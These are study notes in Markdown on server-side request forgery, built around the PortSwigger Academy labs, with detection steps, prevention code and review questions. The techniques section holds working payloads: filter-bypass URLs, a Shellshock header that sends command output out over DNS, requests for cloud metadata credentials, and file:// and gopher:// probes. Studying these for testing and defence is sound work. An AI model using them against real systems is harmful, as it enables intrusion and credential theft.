# Server-side request forgery (SSRF)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *SSRF*

Placeholders: `TARGET` is the vulnerable site, `ALLOWED-HOST` is a host its filter accepts, `INTERNAL-IP` is a back-end host, `COLLABORATOR` is your Burp Collaborator domain and `EXPLOIT-SERVER` is a server you control.

## Description

SSRF lets you choose, fully or partly, where the server sends a request. The request leaves from the server, so it inherits the server's network position and any trust placed in it.

**Why it works**

- **Trust in loopback.** Access control may live in a front-end component that a request from `localhost` never crosses. Admin panels may also skip login for local users or listen on a port that is not exposed.
- **Trust in the internal network.** Back-end systems on private IPs are often unauthenticated because only the network topology protects them.

**Impact:** access to admin functions and internal data, attacks on third parties that appear to come from the victim, and sometimes remote code execution.

**Variants**

| Variant | What you get back | Main use |
| --- | --- | --- |
| Against the server itself | Full response | Reach local admin panels and hidden ports |
| Against other back-end systems | Full response | Scan and use internal services |
| Blind | Nothing in the response | Out-of-band detection, blind attacks on internal hosts |
| Partial URL | Depends | You control only a hostname or path, so impact may be limited |

## How to detect it

**Where to look**

- Parameters containing a full URL (`sourceUrl=http://...`), and also those holding only a hostname or a path.
- The `Referer` header: analytics software may visit the URLs it logs.
- Data formats that can carry URLs, especially XML (see XXE).
- Features that fetch things for you: webhooks, link previews, import from URL, PDF or image generation.

**Test in this order**

1. Replace the value with `http://COLLABORATOR` and poll for interactions.
2. If the response is visible, try `http://localhost/` and `http://127.0.0.1/`, then other ports and internal ranges.
3. If the value is rejected, find out which kind of filter it is: does it block bad values (blacklist) or only accept known ones (whitelist)?
4. If the response is never visible, treat it as blind and rely on out-of-band interactions.

**Reading the result**

| Observation | Meaning |
| --- | --- |
| HTTP interaction from the server | SSRF confirmed |
| DNS interaction only | The server resolved the name, but outbound HTTP is probably filtered. Internal hosts may still be reachable |
| Internal page content in the response | Full SSRF |
| Different error, status or timing per host or port | You can map the internal network |
| `127.0.0.1` blocked but `127.1` accepted | Blacklist that compares strings |
| `http://user@ALLOWED-HOST/` accepted | The filter parses the URL and supports credentials: try parser confusion |

## How to fix or prevent it

The Academy does not cover prevention in this topic, so this section is an addition.

1. **Do not accept URLs from the client.** Send an identifier and build the URL on the server.
2. If the destination must be variable, **allowlist the exact scheme, host and port** using one URL parser, the same one the HTTP client uses.
3. **Resolve the name, check every IP, and connect to the IP you checked.** Reject loopback, private, link-local and reserved ranges in IPv4 and IPv6.
4. **Disable redirects**, or validate every hop again.
5. **Restrict outbound traffic at network level**, so the application host can only reach what it needs.
6. **Require authentication on internal services**, including on loopback, and enforce IMDSv2 on AWS.
7. Do not return raw back-end responses or detailed connection errors.

Vulnerable:

```python
r = requests.get(request.form["sourceUrl"])
return r.text
```

Fixed, with the destination chosen on the server:

```python
CATALOG_API = "http://catalog.internal:8080/catalog/check"

r = requests.get(
    CATALOG_API,
    params={"itemId": int(request.form["itemId"]),
            "branchId": int(request.form["branchId"])},
    allow_redirects=False,
    timeout=3,
)
```

IP check for when the user really must supply a host:

```python
import ipaddress, socket

def safe_ips(host, port):
    ips = set()
    for info in socket.getaddrinfo(host, port, type=socket.SOCK_STREAM):
        ip = ipaddress.ip_address(info[4][0])
        ip = getattr(ip, "ipv4_mapped", None) or ip
        if not ip.is_global or ip.is_multicast:
            raise ValueError("blocked destination")
        ips.add(str(ip))
    return ips  # connect to one of these; resolving again allows DNS rebinding
```

If the network uses NAT64, block `64:ff9b::/96` as well: Python considers it global, but it can contain an internal IPv4 address.

## Techniques and payloads

### 1. Reach the server's own interfaces

**When:** a parameter contains a URL and you can see the response.

**Identify:** `/admin` is denied from your browser but loads through the parameter.

```http
POST /catalog/check HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

sourceUrl=http://localhost/admin
```

Read the returned HTML to find the internal links and actions available.

Lab: Basic SSRF against the local server (Apprentice)

### 2. Scan the internal network

**When:** SSRF works but you do not know which internal hosts exist.

**Identify:** in Intruder, one address stands out by status, length or response time.

```text
sourceUrl=http://192.168.0.§1§:8080/admin
```

Payload type: Numbers, from 1 to 255, step 1. Sort by status code. Mark the port instead to scan ports on a known host.

Lab: Basic SSRF against another back-end system (Apprentice)

### 3. Bypass a blacklist

**When:** `localhost`, `127.0.0.1` or words such as `admin` are blocked.

**Identify:** test host and path separately, because there may be two independent filters. If only the path fails, the host bypass already works.

Alternative forms of 127.0.0.1:

```text
http://127.1/
http://2130706433/
http://017700000001/
http://0x7f000001/
http://0.0.0.0/
http://[::1]/
http://[::ffff:127.0.0.1]/
http://LOCALHOST/
```

Hide a blocked word by double URL-encoding one character (`a` becomes `%2561`):

```text
sourceUrl=http://127.1/%2561dmin
```

Other options: a domain of yours that resolves to 127.0.0.1, or a URL of yours that redirects to the target. Vary the redirect code, and try switching from `http:` to `https:`.

Lab: SSRF with blacklist-based input filter (Practitioner)

### 4. Bypass a whitelist through parser confusion

**When:** only an expected hostname is accepted.

**Identify:** send these one by one. The goal is for the filter and the HTTP client to disagree about which part is the host.

```text
http://user@ALLOWED-HOST/
http://user#@ALLOWED-HOST/
http://user%2523@ALLOWED-HOST/
```

If the first is accepted, the second rejected and the third causes a server error, the server probably tried to connect to `user`. Put the internal host there:

```text
sourceUrl=http://localhost:80%2523@ALLOWED-HOST/admin
```

**Why it works:** the filter still sees an encoded `#`, so it reads `localhost:80...` as credentials and `ALLOWED-HOST` as the host. The client decodes once more, gets a real `#`, and everything after it becomes a fragment.

Other shapes to try, depending on how the filter matches:

```text
https://ALLOWED-HOST:x@EXPLOIT-SERVER/
https://EXPLOIT-SERVER#ALLOWED-HOST
https://ALLOWED-HOST.EXPLOIT-SERVER/
https://EXPLOIT-SERVER\@ALLOWED-HOST/
```

Lab: SSRF with whitelist-based input filter (Expert)

### 5. Bypass a filter through an open redirect

**When:** the filter is strict, but an allowed site has an open redirect and the HTTP client follows redirects.

**Identify:** look for parameters reflected in the `Location` header.

```http
GET /go?next=http://COLLABORATOR HTTP/1.1
Host: TARGET
```

Then feed that URL to the vulnerable parameter:

```text
sourceUrl=/go?next=http://INTERNAL-IP:8080/admin
```

If the redirect URL has several parameters, encode each `&` as `%26`. Otherwise it splits the form body.

Lab: SSRF with filter bypass via open redirection vulnerability (Practitioner)

### 6. Detect blind SSRF

**When:** nothing in the response changes, or the input is a header processed in the background.

**Identify:** a DNS or HTTP interaction in the Collaborator tab. It may take a while, so poll more than once.

```http
GET /item?itemId=1 HTTP/1.1
Host: TARGET
Referer: http://COLLABORATOR
```

Lab: Blind SSRF with out-of-band detection (Practitioner)

### 7. Turn blind SSRF into an attack on internal hosts

**When:** you have confirmed blind SSRF and want to show impact.

**Identify:** look at the HTTP interaction in Collaborator. If it carries one of your own headers, such as `User-Agent`, you can deliver a payload to internal hosts through that header.

The payload must also be out-of-band, because you will not see any response. A classic example is Shellshock, which affects old Bash versions behind CGI scripts:

```http
GET /item?itemId=1 HTTP/1.1
Host: TARGET
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).COLLABORATOR
Referer: http://192.168.0.§1§:8080
```

The reusable idea is the combination: sweep the range, forward a payload in a header, and exfiltrate the output as a DNS subdomain. The Collaborator Everywhere extension helps find which headers trigger requests.

Lab: Blind SSRF with Shellshock exploitation (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### Cloud metadata

Usually the first thing to check on a cloud-hosted target.

```text
# AWS IMDSv1
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# AWS ECS task credentials (path comes from AWS_CONTAINER_CREDENTIALS_RELATIVE_URI)
http://169.254.170.2/v2/credentials/ID

# GCP, needs header Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure, needs header Metadata: true
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

AWS IMDSv2 needs a `PUT` request to get a token, which is then sent as a header. An SSRF limited to `GET` without header control normally cannot reach it. The same applies to GCP and Azure when you cannot add headers.

### Other URL schemes

Test whether the client supports more than HTTP:

```text
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_PING%0d%0a
```

`gopher://` sends raw bytes over TCP, so it can talk to services such as Redis or an internal SMTP server.

### DNS rebinding

If the application validates the IP and then resolves the name again to connect, use a domain with a very short TTL that answers first with a public IP and then with an internal one.

### More places where SSRF hides

- PDF generators and headless browsers: inject `<iframe src="http://localhost/">` into content that gets rendered.
- SVG uploads and image processors that load remote resources.
- OAuth and OpenID: `logo_uri`, `jwks_uri` and `request_uri`.
- The `Host` header or an absolute URL in the request line, when a proxy routes on them.

### Internal ports worth trying

`80, 443, 2375 (Docker), 3000, 5000, 5601 (Kibana), 6379 (Redis), 8000, 8080, 8443, 8500 (Consul), 9200 (Elasticsearch), 10250 (kubelet)`

### Avoiding false positives

- Check the source IP of the interaction. It may come from your own browser, an email scanner or a link-preview bot instead of the target.
- A DNS lookup alone is weak evidence. Look for HTTP, or show a measurable difference between internal hosts.
- A feature that fetches external URLs by design is not a finding by itself. Show access to something internal.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why is a DNS interaction weak evidence of SSRF?</summary>

It only shows that something resolved the name. That can be a resolver, a security product or a validation step that never connects. An HTTP request from the server's own address proves that a connection was made.

</details>

<details>
<summary>What does IMDSv2 stop, and what does it not stop?</summary>

It needs a `PUT` to obtain a token and then a header with that token, so an SSRF that controls only the URL of a `GET` cannot use it. It does not help if the attacker controls the method and headers, or already runs code on the machine. IMDSv1 must also be disabled, because both can be active.

</details>

<details>
<summary>The application resolves the host, confirms that the IP is public and then requests the URL. What is wrong?</summary>

The HTTP client resolves the name again. A domain with a very short TTL can return a public address first and an internal one later (DNS rebinding). The connection must use the validated address, and each redirect needs the same check.

</details>

<details>
<summary>Why should the network restrict outbound traffic if the URL validation is correct?</summary>

Validation depends on two components reading the URL in the same way, and on every feature using it. A parser difference, a new library or an overlooked PDF generator is enough to avoid it. Limiting which systems the service can reach reduces the impact of that failure.

</details>

## References

- [A new era of SSRF (Top 10 web hacking techniques of 2017)](https://portswigger.net/research/top-10-web-hacking-techniques-of-2017)
- [Cracking the lens: Targeting auxiliary systems](https://portswigger.net/research/cracking-the-lens-targeting-https-hidden-attack-surface#aux)
- [Cracking the lens: Remote client exploits](https://portswigger.net/research/cracking-the-lens-targeting-https-hidden-attack-surface#remoteclient)
- [URL validation bypass cheat sheet](https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet)
